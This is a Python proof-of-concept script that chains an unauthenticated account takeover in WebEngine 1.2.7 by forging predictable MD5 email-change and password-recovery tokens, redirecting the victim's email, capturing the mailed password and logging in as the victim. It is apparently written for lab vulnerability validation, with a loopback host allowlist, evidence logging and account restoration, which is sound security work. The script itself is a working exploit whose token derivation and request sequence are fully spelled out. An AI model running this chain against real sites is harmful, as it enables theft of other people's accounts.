#!/usr/bin/env python3
"""Consolidated WebEngine 1.2.7 account-takeover PoC.

Chain (all steps unauthenticated):
  1. derive the e-mail change token  (class.account.php:392)
  2. GET /verifyemail/?op=3&uid&email&key  -> victim's mail_addr replaced
  3. derive the recovery token       (class.common.php:263)
  4. GET /forgotpassword/?ui&ue&key  -> new password mailed to the attacker mailbox
  5. POST /login/ with that password -> session as the victim

Only a host listed in authorization.allowed_hosts is accepted (loopback by default),
only the two accounts named in the config are touched, and both are restored at the end.

Usage:
  python3 poc_full_ato.py --target http://127.0.0.1:8080 \
      --config lab/test_config.json --output evidence/
"""
from __future__ import annotations

import argparse
import hashlib
import json
import logging
import os
import re
import subprocess
import sys
import time
from datetime import datetime, timezone
from pathlib import Path
from urllib.parse import quote, urljoin, urlparse

import requests

LOGGER = logging.getLogger("ato")

MARKERS = {
    "email_changed": "successfully changed",
    "recovery_sent": "sent you an email with your new password",
    "login_failed": "alert-danger",
}


# --------------------------------------------------------------------------- helpers
def md5(value: str) -> str:
    return hashlib.md5(value.encode()).hexdigest()


def epoch_2359(day: datetime) -> int:
    """PHP strtotime(date("m/d/Y 23:59")) with date.timezone=UTC."""
    return int(datetime(day.year, day.month, day.day, 23, 59, tzinfo=timezone.utc).timestamp())


def email_change_key(username: str, current_email: str, new_email: str) -> str:
    now = datetime.now(timezone.utc)
    return md5(md5(username) + md5(current_email) + md5(str(epoch_2359(now))) + md5(new_email))


def recovery_key(guid: str, username: str) -> str:
    return md5(f"{guid}{username}{datetime.now(timezone.utc).strftime('%m-%d-%Y')}")


def snap(account: dict) -> dict:
    """Database snapshot for evidence: never persist the password value."""
    if not account:
        return {}
    return {**account, "password": "***redacted***"}


def mask(value: str, keep: int = 8) -> str:
    return value if len(value) <= keep else f"{value[:keep]}...({len(value)} chars)"


def scrub(text: str) -> str:
    if not text:
        return text
    text = re.sub(r"([\"'][A-Za-z_]*(?:pwd|password)[A-Za-z_]*[\"']\s*:\s*)[\"'][^\"']*[\"']", r'\1"***"', text)
    text = re.sub(r"(webengineLogin_pwd|webengineRegister_pwd|webengineRegister_pwdc)=([^&\s]+)", r"\1=***", text)
    text = re.sub(r"(?i)(password|passwd|pwd)\s*[=:]\s*[^\s<&]+", r"\1=***", text)
    text = re.sub(r"(?i)(Cookie|Set-Cookie):\s*[^\r\n]+", r"\1: ***", text)
    text = re.sub(r"(?i)\b(key|ac)=([a-f0-9]{32})", lambda m: f"{m.group(1)}={m.group(2)[:8]}...", text)
    return text


def ensure_authorized(target: str, cfg: dict) -> str:
    parsed = urlparse(target)
    if parsed.scheme not in ("http", "https"):
        raise SystemExit(f"refusing target without http(s): {target}")
    host = (parsed.hostname or "").lower()
    allowed = [h.lower() for h in cfg["authorization"]["allowed_hosts"]]
    if host not in allowed:
        raise SystemExit(f"refusing {host!r}: not in authorization.allowed_hosts {allowed}")
    return host


# --------------------------------------------------------------------------- database
class LabDB:
    def __init__(self, cfg: dict):
        db = cfg["database"]
        self.container = db["container"]
        self.sqlcmd = db["sqlcmd"]
        self.database = db["database"]
        self.user = db["user"]
        self.password = self._password(db)

    @staticmethod
    def _password(db: dict) -> str:
        env = db.get("password_env")
        if env and os.environ.get(env):
            return os.environ[env]
        path = db.get("password_file")
        if path and Path(path).exists():
            payload = json.loads(Path(path).read_text(encoding="utf-8"))
            key = db.get("password_json_key", "SQL_DB_PASS")
            if payload.get(key):
                return payload[key]
        raise SystemExit("cannot resolve lab DB password (env or password_file)")

    def _run(self, query: str) -> str:
        args = ["podman", "exec", self.container, self.sqlcmd,
                "-S", "127.0.0.1", "-U", self.user, "-P", self.password, "-C",
                "-d", self.database, "-h", "-1", "-W", "-s", "|", "-f", "65001",
                "-Q", "SET NOCOUNT ON; " + query]
        res = subprocess.run(args, capture_output=True, text=True, timeout=90)
        if res.returncode != 0:
            raise RuntimeError((res.stderr or res.stdout).strip())
        return res.stdout.replace("\r", "").strip()

    def one(self, query: str) -> str:
        lines = [ln.strip() for ln in self._run(query).splitlines() if ln.strip()]
        return lines[0] if lines else ""

    def account(self, username: str) -> dict:
        out = self._run("SELECT memb_guid, memb___id, mail_addr, memb__pwd "
                        f"FROM MEMB_INFO WHERE memb___id='{username}'")
        if not out:
            return {}
        parts = [p.strip() for p in out.splitlines()[0].split("|")]
        if len(parts) < 4:
            return {}
        return {"guid": parts[0], "username": parts[1], "email": parts[2], "password": parts[3]}


# --------------------------------------------------------------------------- http
class Actor:
    def __init__(self, base: str, timeout: int, out: Path, name: str):
        self.base = base.rstrip("/") + "/"
        self.timeout = timeout
        self.out = out
        self.name = name
        self.session = requests.Session()
        self.session.headers["User-Agent"] = "webengine-ato-poc/1.0"
        self.n = 0

    def call(self, method: str, path: str, *, data=None, note: str = ""):
        url = path if path.startswith("http") else urljoin(self.base, path.lstrip("/"))
        self.n += 1
        t0 = time.time()
        resp = self.session.request(method, url, data=data, timeout=self.timeout, allow_redirects=False)
        idx = f"{self.name}-{self.n:02d}"
        meta = {
            "id": idx, "actor": self.name, "note": note, "method": method,
            "url": scrub(resp.url), "request_body": scrub(json.dumps(data)) if data else None,
            "status": resp.status_code, "location": scrub(resp.headers.get("Location", "")),
            "elapsed_ms": round((time.time() - t0) * 1000, 1), "bytes": len(resp.content),
        }
        (self.out / "requests" / f"{idx}.json").write_text(json.dumps(meta, indent=2), encoding="utf-8")
        (self.out / "responses" / f"{idx}.html").write_text(
            f"<!-- {method} {scrub(resp.url)} -> {resp.status_code} -->\n" + scrub(resp.text), encoding="utf-8")
        return resp

    def login(self, username: str, password: str):
        return self.call("POST", "login/", data={
            "webengineLogin_user": username,
            "webengineLogin_pwd": password,
            "webengineLogin_submit": "submit",
        }, note="login")


# --------------------------------------------------------------------------- mail
def newest_mail(maildir: Path, since: float, recipient: str) -> tuple[str, Path | None]:
    candidates = []
    for path in Path(maildir).glob("*.eml"):
        if path.stat().st_mtime < since - 1:
            continue
        text = path.read_text(encoding="utf-8", errors="replace")
        if recipient.lower() in text.lower():
            candidates.append((path.stat().st_mtime, path, text))
    if not candidates:
        return "", None
    _, path, text = max(candidates, key=lambda item: item[0])
    return text, path


def mail_to(text: str) -> str:
    match = re.search(r"^To:\s*(.+)$", text, re.M)
    return match.group(1).strip() if match else ""


# --------------------------------------------------------------------------- results
class Results:
    def __init__(self):
        self.items = []

    def add(self, step: str, name: str, ok: bool, observed: str, detail: str = "", evidence=None):
        self.items.append({
            "step": step, "name": name, "status": "PASS" if ok else "FAIL",
            "observed": observed, "detail": scrub(detail), "evidence": evidence or {},
        })
        LOGGER.info("%-6s %-46s %s", step, name, "PASS" if ok else "FAIL")
        if detail:
            LOGGER.info("       %s", scrub(detail))

    def counts(self):
        out = {"PASS": 0, "FAIL": 0}
        for item in self.items:
            out[item["status"]] += 1
        return out


# --------------------------------------------------------------------------- main
def main() -> int:
    ap = argparse.ArgumentParser(description="WebEngine 1.2.7 full ATO chain PoC (lab only)")
    ap.add_argument("--target", default="http://127.0.0.1:8080")
    ap.add_argument("--config", default="lab/test_config.json")
    ap.add_argument("--output", default="evidence")
    ap.add_argument("--keep-changes", action="store_true", help="do not restore the lab accounts")
    args = ap.parse_args()

    out = Path(args.output)
    for sub in ("requests", "responses"):
        (out / sub).mkdir(parents=True, exist_ok=True)

    logging.basicConfig(
        level=logging.INFO,
        format="%(asctime)s %(levelname)-7s %(message)s",
        handlers=[logging.FileHandler(out / "execution.log", mode="a", encoding="utf-8"),
                  logging.StreamHandler(sys.stdout)],
    )

    cfg = json.loads(Path(args.config).read_text(encoding="utf-8"))
    host = ensure_authorized(args.target, cfg)
    timeout = int(cfg.get("timeout_seconds", 20))
    LOGGER.info("target=%s host=%s authorized=yes", args.target, host)

    victim_cfg = cfg["accounts"]["victim"]
    attacker_cfg = cfg["accounts"]["attacker"]
    destination = cfg["accounts"]["attacker_destination_email"]
    maildir = Path(cfg["smtp_evidence_dir"])
    results = Results()

    db = LabDB(cfg)
    LOGGER.info("database reachable: %s", db.one("SELECT @@VERSION").splitlines()[0][:40])

    # preflight: CMS reachable, fixtures clean
    probe = requests.get(args.target.rstrip("/") + "/", timeout=timeout)
    results.add("S0", "target responds and is the lab CMS", probe.status_code == 200 and "WebEngine" in probe.text,
                f"HTTP {probe.status_code}")
    victim = db.account(victim_cfg["username"])
    attacker = db.account(attacker_cfg["username"])
    if not victim or not attacker:
        LOGGER.error("lab accounts missing")
        return 2
    if victim["email"] != victim_cfg["email"] or victim["password"] != victim_cfg["password"]:
        LOGGER.info("restoring fixtures before the run")
        db.one(f"UPDATE MEMB_INFO SET mail_addr='{victim_cfg['email']}', memb__pwd='{victim_cfg['password']}' "
               f"WHERE memb___id='{victim_cfg['username']}'")
        victim = db.account(victim_cfg["username"])

    before = {"victim": snap(victim), "attacker": snap(attacker)}
    (out / "database_before.json").write_text(json.dumps(before, indent=2), encoding="utf-8")
    LOGGER.info("victim guid=%s email=%s", victim["guid"], victim["email"])

    anon = Actor(args.target, timeout, out, "anon")
    login_actor = Actor(args.target, timeout, out, "victim")

    # ---------------------------------------------------------------- step 1
    LOGGER.info("--- step 1: e-mail change token ---")
    t_token = time.time()
    email_key = email_change_key(victim_cfg["username"], victim["email"], destination)
    LOGGER.info("derived email token %s in %.1f us", mask(email_key), (time.time() - t_token) * 1e6)

    mails_before = len(list(maildir.glob("*.eml")))
    r1 = anon.call("GET", f"{cfg['endpoints']['verify_email']}?op=3&uid={victim['guid']}"
                           f"&email={quote(destination)}&key={email_key}",
                   note="STEP1 forged e-mail change token, no session")
    after_change = db.account(victim_cfg["username"])
    changed = after_change["email"] == destination
    results.add("S1", "forged e-mail token accepted without a session",
                r1.status_code == 200 and MARKERS["email_changed"] in r1.text and changed,
                f"HTTP {r1.status_code}; mail_addr={after_change['email']}",
                f"GET verifyemail op=3 uid={victim['guid']}", {"request": "requests/anon-01.json"})
    mails_after = len(list(maildir.glob("*.eml")))
    results.add("S2", "no notification is sent on the forged path",
                mails_after == mails_before,
                f"mailbox count {mails_before} -> {mails_after}",
                "the victim is never told the address changed")

    (out / "database_after_email_change.json").write_text(json.dumps({
        "stage": "after_email_change", "victim": snap(after_change), "attacker": snap(attacker),
    }, indent=2), encoding="utf-8")

    # ---------------------------------------------------------------- step 2
    LOGGER.info("--- step 2: password recovery to the attacker mailbox ---")
    t0 = time.time()
    rec_key = recovery_key(victim["guid"], victim_cfg["username"])
    LOGGER.info("derived recovery token %s", mask(rec_key))
    r2 = anon.call("GET", f"{cfg['endpoints']['forgot_password']}?ui={victim['guid']}"
                           f"&ue={quote(destination)}&key={rec_key}",
                   note="STEP2 forged recovery token with attacker address")
    mail_text, mail_path = newest_mail(maildir, t0, destination)
    pw_match = re.search(r"\b(\d{8})\b", mail_text)
    results.add("S3", "forged recovery token accepted",
                r2.status_code == 200 and MARKERS["recovery_sent"] in r2.text,
                f"HTTP {r2.status_code}", "", {"request": "requests/anon-02.json"})
    results.add("S4", "new password delivered to the attacker address",
                bool(pw_match) and destination.lower() in mail_to(mail_text).lower(),
                f"To: {mail_to(mail_text) or 'none'}; password={'captured' if pw_match else 'missing'}",
                f"file={mail_path.name if mail_path else 'none'}",
                {"mail": str(mail_path) if mail_path else ""})

    new_password = pw_match.group(1) if pw_match else ""

    # ---------------------------------------------------------------- step 3
    LOGGER.info("--- step 3: authenticate as the victim ---")
    logged_in = False
    if new_password:
        r3 = login_actor.login(victim_cfg["username"], new_password)
        logged_in = r3.status_code in (301, 302) and "usercp" in r3.headers.get("Location", "").lower()
        results.add("S5", "login with the recovered password succeeds", logged_in,
                    f"HTTP {r3.status_code} -> {r3.headers.get('Location', '')}",
                    "authenticated session established", {"request": "requests/victim-01.json"})
        if logged_in:
            page = login_actor.call("GET", "usercp/myaccount/", note="STEP3 authenticated account page")
            results.add("S6", "session grants access to the victim's account page",
                        page.status_code == 200 and victim_cfg["username"] in page.text,
                        f"HTTP {page.status_code}, username present={victim_cfg['username'] in page.text}")
    else:
        results.add("S5", "login with the recovered password succeeds", False, "no password captured")

    # ---------------------------------------------------------------- control
    LOGGER.info("--- control: original password must no longer work ---")
    control = Actor(args.target, timeout, out, "control").login(victim_cfg["username"], victim_cfg["password"])
    old_rejected = not (control.status_code in (301, 302) and "usercp" in control.headers.get("Location", "").lower())
    results.add("S7", "original victim password is no longer valid", old_rejected,
                f"HTTP {control.status_code} -> {control.headers.get('Location', 'no redirect')}")

    # ---------------------------------------------------------------- cleanup
    if not args.keep_changes:
        db.one(f"UPDATE MEMB_INFO SET mail_addr='{victim_cfg['email']}', memb__pwd='{victim_cfg['password']}' "
               f"WHERE memb___id='{victim_cfg['username']}'")
        db.one(f"UPDATE MEMB_INFO SET mail_addr='{attacker_cfg['email']}', memb__pwd='{attacker_cfg['password']}' "
               f"WHERE memb___id='{attacker_cfg['username']}'")
    after = {
        "victim_after": snap(db.account(victim_cfg["username"])),
        "attacker_after": snap(db.account(attacker_cfg["username"])),
        "restored": not args.keep_changes,
    }
    (out / "database_after.json").write_text(json.dumps(after, indent=2), encoding="utf-8")
    restored = db.account(victim_cfg["username"])
    results.add("S8", "lab accounts restored to their original state",
                restored["email"] == victim_cfg["email"] and restored["password"] == victim_cfg["password"],
                f"victim email={restored['email']}")

    counts = results.counts()
    by_step = {item["step"]: item["status"] for item in results.items}
    ato = (by_step.get("S1") == "PASS" and by_step.get("S5") == "PASS"
           and by_step.get("S6") == "PASS")
    payload = {
        "tool": "poc_full_ato",
        "title": "WebEngine 1.2.7 account takeover via predictable email-change and recovery tokens",
        "target": args.target,
        "timestamp": datetime.now(timezone.utc).isoformat(),
        "authorization": cfg["authorization"],
        "accounts": {"victim": victim_cfg["username"], "attacker": attacker_cfg["username"]},
        "tokens": {
            "email_change_derivation": "md5(md5(username)+md5(current_email)+md5(epoch(today 23:59))+md5(new_email))",
            "email_change_token": mask(email_key),
            "recovery_derivation": 'md5(guid + username + date("m-d-Y"))',
            "recovery_token": mask(rec_key),
        },
        "counts": counts,
        "ato_confirmed": ato,
        "steps": results.items,
        "artifacts": {
            "database_before": "database_before.json",
            "database_after_email_change": "database_after_email_change.json",
            "database_after": "database_after.json",
            "requests": "requests/",
            "responses": "responses/",
            "log": "execution.log",
        },
    }
    (out / "test_results.json").write_text(json.dumps(payload, indent=2), encoding="utf-8")

    LOGGER.info("summary: %s  ato_confirmed=%s", counts, ato)
    LOGGER.info("evidence written to %s", out.resolve())
    return 0 if ato else 1


if __name__ == "__main__":
    sys.exit(main())
